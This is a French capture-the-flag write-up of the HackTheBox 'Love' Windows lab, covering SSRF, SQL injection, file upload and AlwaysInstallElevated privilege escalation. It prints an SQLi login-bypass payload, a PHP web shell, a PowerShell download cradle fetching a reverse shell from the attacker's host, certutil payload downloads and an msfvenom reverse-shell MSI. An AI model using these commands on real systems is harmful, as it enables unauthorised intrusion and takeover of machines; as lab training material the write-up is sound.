---
description: >-
  Love HackTheBox Easy Windows machine writeup covering SQL injection (SQLI), Server Side Request Forgery (SSRF), File Upload Abuse, and Exploiting Voting System, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Love HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/344" %}

{% hint style="warning" %}
**Skills:**

* SQL injection (SQLI)
* Server Side Request Forgery (SSRF)
* File Upload Abuse
* Exploiting Voting System
* Abusing AlwaysInstallElevated (msiexec/msi file)
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1199).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1200).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :** Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.239 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1201).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :** Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1202).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :** Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,135,139,443,445,3306,5000,5040,5985,5986,7680,47001,49664,49665,49666,49667,49668,49669,49670 10.10.10.239 -oN targeted
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1204).png" alt=""><figcaption></figcaption></figure></div>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1205).png" alt=""><figcaption></figcaption></figure></div>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (1206).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche de répertoires :**

Nous utilisons Gobuster pour rechercher des répertoires sur le site:

```bash
gobuster dir -u http://love.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (1207).png" alt=""><figcaption></figcaption></figure>

Dans le répertoire `admin`, nous découvrons un panneau de gestion.

<figure><img src="../../../.gitbook/assets/image (1212).png" alt=""><figcaption></figcaption></figure>

## Exploitation du Voting System :

Dans ce cas, il existe deux manières d'exploiter le panneau de gestion du Voting System :

### 1. Vulnerability SSRF:

Le port 443 révèle un sous-domaine `staging.love.htb` que nous ajoutons à notre fichier `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/image (1223).png" alt="" width="563"><figcaption></figcaption></figure>

Ce site permet d’effectuer des scans de sites via une URL.

<figure><img src="../../../.gitbook/assets/image (1224).png" alt=""><figcaption></figcaption></figure>

En scannant `localhost:5000` (inaccessible de l’extérieur), nous découvrons des identifiants :

`admin: @LoveIsInTheAir!!!!`

<figure><img src="../../../.gitbook/assets/image (1225).png" alt=""><figcaption></figcaption></figure>

Note : À l’extérieur, le message "_You don't have permission to access this resource_." est affiché, bloquant ainsi l’accès.

<figure><img src="../../../.gitbook/assets/image (1226).png" alt="" width="563"><figcaption></figcaption></figure>

### **2. Vulnerability SQL Injection (**[**SQLi**](../../../web/sql-injection/)**) :**

Avec `searchsploit`, nous recherchons des vulnérabilités spécifiques au Voting System et trouvons le payload suivant :

<figure><img src="../../../.gitbook/assets/image (1214).png" alt=""><figcaption></figcaption></figure>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1213).png" alt=""><figcaption></figcaption></figure></div>

`login=yea&password=admin&username=dsfgdf' UNION SELECT 1,2,"$2y$12$jRwyQyXnktvFrlryHNEhXOeKQYX7/5VK2ZdfB9f/GcJLuPahJWZ9K",4,5,6,7 from INFORMATION_SCHEMA.SCHEMATA;-- -`

En utilisant Burp Suite, nous accédons au dashboard.

<figure><img src="../../../.gitbook/assets/image (1216).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1215).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Upload Files:

Une fois dans le dashboard, une option permet de créer un nouvel utilisateur. Nous créons un fichier `cmd.php` qui permettra d’exécuter des commandes sur le serveur :

<figure><img src="../../../.gitbook/assets/image (1217).png" alt=""><figcaption></figcaption></figure>

```bash
<?php
echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
?>
```

<figure><img src="../../../.gitbook/assets/image (1218).png" alt="" width="482"><figcaption></figcaption></figure>

Le panneau n’applique aucune vérification de sécurité, nous permettant d'injecter des commandes (e.g., `whoami`). En testant une commande de ping, nous vérifions la connexion :

<figure><img src="../../../.gitbook/assets/image (1219).png" alt=""><figcaption></figcaption></figure>

on va voir si il peut lancer un ping

<pre class="language-bash"><code class="lang-bash">ping 10.10.14.10
<strong>tcpdump -i tun0 icmp
</strong></code></pre>

Comme nous recevons la réponse, nous confirmons la possibilité d’exécuter des commandes sur la machine cible

<figure><img src="../../../.gitbook/assets/image (1220).png" alt="" width="563"><figcaption></figcaption></figure>

**Exécution d'une commande Powershell pour un reverse shell**

Une fois que nous voyons que nous pouvons exécuter des commandes, nous allons télécharger dans notre équipe le script `PS.ps1`.

{% embed url="https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1" %}

À la fin du script, nous ajoutons la ligne suivante :

```bash
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.10 -Port 4444
```

<figure><img src="../../../.gitbook/assets/image (1221).png" alt=""><figcaption></figcaption></figure>

Nous allons créer un serveur web avec le script `PS.ps1`

```bash
python3 -m http.server 80
```

Ensuite, nous allons modifier la commande pour pointer vers notre serveur web :

{% code overflow="wrap" %}
```bash
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.10/PS.ps1')"
```
{% endcode %}

Finalement, nous nous mettons en écoute sur le port 4444 :

```bash
rlwrap nc -nlvp 4444
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1025).png" alt=""><figcaption></figcaption></figure></div>

### Flag user.txt:

<figure><img src="../../../.gitbook/assets/image (1222).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

### **Reconnaissance avec WIN-peacex64.exe** <a href="#reconnaissance-avec-win-peacex64.exe" id="reconnaissance-avec-win-peacex64.exe"></a>

Pour effectuer une élévation de privilèges sur un serveur Windows, nous allons d'abord utiliser l'outil de reconnaissance `winPEAS`.

{% embed url="https://github.com/peass-ng/PEASS-ng/releases/tag/20220214" %}

Téléchargement de l'outil de reconnaissance WIN-peacex64.exe.

```purebasic
certutil.exe -f -urlcache -split http://10.10.14.10/winPEASx64.exe winPeas.exe
```

<figure><img src="../../../.gitbook/assets/image (2328).png" alt=""><figcaption></figcaption></figure>

```powershell
.\winPEAS.exe
```

<figure><img src="../../../.gitbook/assets/image (2330).png" alt=""><figcaption></figcaption></figure>

### Checking AlwaysInstallElevated

L'outil `winPEAS` vérifie divers paramètres de sécurité sur le système. Nous nous intéressons particulièrement à la clé de registre `AlwaysInstallElevated`. Si cette clé est définie sur `1` dans `HKLM` (HKEY\_LOCAL\_MACHINE), cela indique que tous les fichiers `.msi` peuvent être installés avec des privilèges élevés, ce qui constitue une vulnérabilité.

<figure><img src="../../../.gitbook/assets/image (2332).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#alwaysinstallelevated" %}

**Création d'un fichier .msi pour obtenir un reverse shell**

Pour tirer parti de cette vulnérabilité, nous allons créer un fichier `.msi` qui, une fois exécuté, nous fournira un reverse shell. Nous utilisons `msfvenom` pour générer ce fichier :

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.10 LPORT=443 --platform windows -a x64 -f msi -o reverse.msi
```

**Transfert du fichier .msi**\
Après avoir créé le fichier, nous devons le transférer sur la machine cible :

```bash
certutil.exe -f -urlcache -split http://10.10.14.10/reverse.msi reverse.msi
```

<figure><img src="../../../.gitbook/assets/image (2333).png" alt=""><figcaption></figcaption></figure>

**Écoute sur le port 443**\
Avant d'exécuter le fichier `.msi`, nous devons nous mettre en écoute sur le port que nous avons spécifié. Utilisons `nc` (netcat) pour cela :

```powershell
rlwrap nc -nlvp 443
```

**Exécution de la commande d'installation**\
Enfin, nous exécutons le fichier `.msi` en utilisant `msiexec`, ce qui déclenche l'installation silencieuse :

```powershell
msiexec /quiet /qn /i reverse.msi
```

<figure><img src="../../../.gitbook/assets/image (2334).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2335).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{EBDB5A49-677A-4F86-9619-69F0AC95E833}.png" alt="" width="524"><figcaption></figcaption></figure>
